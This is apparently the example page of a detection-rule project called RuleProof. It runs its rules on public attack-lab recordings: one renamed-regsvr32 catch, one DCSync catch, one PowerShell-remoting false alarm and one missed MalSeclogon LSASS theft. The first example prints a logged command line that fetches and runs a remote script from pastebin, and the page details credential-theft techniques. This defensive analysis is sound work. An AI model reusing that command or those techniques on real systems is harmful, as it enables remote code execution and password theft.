# Four examples to follow

Two attacks that RuleProof catches, one false alarm, and one attack it does not see. The logs are public recordings made by other people in test labs. Every output below is copied from a real run by [`tools/examples.py`](../tools/examples.py).

To follow along, [install RuleProof](../README.md#run-it-yourself) and run `ruleproof fetch` once.

| | Example | Result |
|---|---|---|
| 1 | [A chat app that is not a chat app](#1-a-chat-app-that-is-not-a-chat-app) | Caught |
| 2 | [Someone copies every password in the company](#2-someone-copies-every-password-in-the-company) | Caught |
| 3 | [Someone lists the running programs](#3-someone-lists-the-running-programs) | False alarm |
| 4 | [A password theft that looks normal](#4-a-password-theft-that-looks-normal) | Missed |

## 1. A chat app that is not a chat app

**The situation.** A program called `jabber.exe` starts on a Windows computer. Jabber is a real chat app, so the name looks harmless.

```console
$ ruleproof scan exec_sysmon_1_lolbin_renamed_regsvr32_scrobj.evtx

HIGH  Trusted Windows Binary Runs a Remote or Inline Script  T1218.005, T1218.010, T1218.011, T1220
exec_sysmon_1_lolbin_renamed_regsvr32_scrobj.evtx, 1 matching event

  record 16839  event 1  IEWIN7  2019-05-12T18:48:52
    Image           C:\ProgramData\jabber.exe
    CommandLine     jabber.exe  /u /s /i:http://pastebin.com/raw/H4A4iDTA .\jabber.dll
    ParentImage     C:\Windows\System32\cmd.exe
    User            IEWIN7\IEUser

  What to do first
    1. Open the web address only in a sandbox, or look it up in a threat intelligence service.
    2. List what the program started next. A shell is a strong sign.
    3. Find how the user got here: email, browser or another program.
    4. Block the address and search for it across all hosts.

1 alert in 1 file, 2 events read
```

**What gives it away.** Look at `CommandLine`. A chat app has no reason to be started with `/i:http://pastebin.com/...`. These are the options of `regsvr32`, a Windows tool. The attacker copied it, gave it a new name, and used it to download a script and run it.

**What to do next.** Follow the four steps in the output. The most important one is to see what `jabber.exe` started afterwards.

**Why it is interesting.** My [first draft](../rules/drafts/script-proxy-execution.yml) looked for the name `regsvr32.exe` and missed this. The [final rule](../rules/script-proxy-execution.yml) looks at the options instead.

## 2. Someone copies every password in the company

**The situation.** In a Windows network, the servers that check passwords are called domain controllers. They copy password data to each other all day. In this recording, something else asks for a copy.

```console
$ ruleproof scan CA_DCSync_4662.evtx --limit 1

CRITICAL  DCSync by a Non-machine Account  T1003.006
CA_DCSync_4662.evtx, 3 matching events

  record 202791  event 4662  DC1.insecurebank.local  2019-05-08T02:10:43
    SubjectUserName Administrator
    AccessMask      0x100
    Properties      %%7688 {1131f6aa-9c07-11d1-f79f-00c04fc2dcd2} {19195a5b-6da0-11d0-afd3-00c04fd930c9}

  and 2 more

  What to do first
    1. Confirm the account is not a directory sync service, such as Microsoft Entra Connect.
    2. Find the logon session (SubjectLogonId) and the computer it came from.
    3. Treat every password hash in the domain as stolen until shown otherwise. Escalate immediately.
    4. Do not reset the krbtgt account alone. The incident lead has to plan that.

3 alerts in 1 file, 3 events read
```

**What gives it away.** `Properties` holds an ID that starts with `1131f6aa`. It means "send me the changes in the directory". That is normal between domain controllers, and their account names end in `$`. This request came from `Administrator`, a person's account.

**What to do next.** Escalate straight away. If it is real, the attacker can now have the password hash of every account.

**What this does not show.** The seven normal machines never logged this type of event, so I could not measure false alarms for this rule. The results say "no logs" instead of zero.

## 3. Someone lists the running programs

**The situation.** Someone connects to another computer with PowerShell and runs `Get-Process`, which lists the running programs. The recording is from an attack exercise, but this step steals nothing.

```console
$ ruleproof scan covenant_psremoting_command.zip --limit 1

HIGH  LSASS memory read by a suspicious caller  T1003.001
covenant_psremoting_command.zip, 9 matching events

  record 479077  event 10  WORKSTATION6.theshire.local  2020-08-06 11:56:25
    SourceImage     C:\windows\system32\wsmprovhost.exe
    TargetImage     C:\windows\system32\lsass.exe
    GrantedAccess   0x1f3fff
    CallTrace       C:\windows\SYSTEM32\ntdll.dll+9c534|C:\windows\System32\KERNELBASE.dll+2726e|C:\windows\assembly\NativeImages_v4.0.30319_64\System\36b90e5ba6d9ea1017a...

  and 8 more

  What to do first
    1. Look at the source program: is it a known tool, in its normal folder?
    2. Find out which user ran it, and whether an administrator was working there at that time.
    3. Open the parent process. Word, a browser or wmiprvse.exe above it makes this urgent.
    4. Look for a large new file or a .dmp file from the same process in the next minutes.
    5. If nothing explains it, isolate the host and treat every account logged in there as exposed.

9 alerts in 1 file, 4,284 events read
```

**Why the alert is wrong.** `wsmprovhost.exe` is the Windows program behind PowerShell remoting. To build its list it opened every running program, and LSASS, which holds the passwords, is one of them. In the same recording it asked for access to 36 different programs, not only LSASS. That is what a program does when it makes a list, not when it goes after one target.

<details>
<summary>Check that number yourself</summary>

```console
$ python -c "from ruleproof import data, events; t = [e['TargetImage'].lower() for e in events.read_otrf(data.holdout_recording('lateral_movement/host/covenant_psremoting_command.zip')) if e['EventID'] == 10 and 'wsmprovhost' in e.get('SourceImage', '')]; print(len(t), 'requests for', len(set(t)), 'different programs')"

1445 requests for 36 different programs
```

</details>

**Why the rule fell for it.** The rule treats code that belongs to no file on disk as suspicious, because password stealers often run that way. PowerShell also builds code in memory while it runs, so it looks the same.

**What to do next.** Check who connected and from where. If it is an administrator doing their job, close the alert. A company that uses PowerShell remoting every day would see this often, and would need to tune the rule first. I left it as it is, because fixing it on this recording would turn my test data into training data.

## 4. A password theft that looks normal

**The situation.** A tool called MalSeclogon tricks a Windows service into helping it, then opens LSASS to read passwords.

```console
$ ruleproof scan tutto_malseclogon.evtx

No alerts in 1 file, 15 events read
That does not prove the logs are clean. It only means that none of these rules matched.
```

**Why it found nothing.** The theft is in the recording, at record 619520:

```
SourceImage     Z:\bouss\Downloads\MalSeclogon-master\x64\Debug\MalSeclogon.exe
TargetImage     C:\Windows\system32\lsass.exe
GrantedAccess   0x1410
CallTrace       C:\Windows\SYSTEM32\ntdll.dll+a0104|...
```

The request goes in through `ntdll.dll` and asks for `0x1410`, just like some ordinary installers do. The rule sees nothing unusual about it.

**The trade.** [Version 1](../rules/lsass-memory-access.yml) of the rule catches this one. It also raised 6,250 alerts on seven normal machines. [Version 2](../rules/next/lsass-memory-access-v2.yml) raised 2 on the same machines, and pays for it with misses like this.

**What would catch it.** Something other than LSASS access. [WinTrace](write-up.md#compared-with-my-earlier-tool), an earlier project of mine, also notices the odd logon that this tool creates a moment before (record 329918).
